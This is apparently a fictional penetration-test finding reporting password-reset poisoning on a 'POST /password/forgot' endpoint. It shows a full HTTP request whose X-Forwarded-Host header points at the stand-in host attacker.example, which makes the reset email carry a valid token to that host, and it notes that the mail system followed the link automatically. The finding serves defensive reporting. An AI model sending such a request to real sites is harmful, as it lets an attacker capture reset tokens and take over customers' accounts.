---
finding: OAFS-0075
finding_revision: 1
fictional: true
groups:
  - name: Password reset
    risk: high
    rationale: >-
      Anyone could send customers a genuine email with a link to another host. The
      customers' mail systems were seen to open links automatically.
    modifiers:
      - id: link-is-opened-automatically
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: POST, path: /password/forgot, parameter: X-Forwarded-Host header, role: Unauthenticated}
---

## Technical Details

A password reset was requested for a test account through `POST /password/forgot`, with a different host in the `X-Forwarded-Host` header:

```http
POST /password/forgot HTTP/1.1
Host: energy.example.com
X-Forwarded-Host: attacker.example
Content-Type: application/x-www-form-urlencoded

email=tester%40example.com
```

The email contained a link to that host together with the reset token:

```text
https://attacker.example/password/reset?token=[removed]
```

The token was valid when it was used on the correct host. The mail system of the test account requested the link within 20 seconds, before the message was opened.
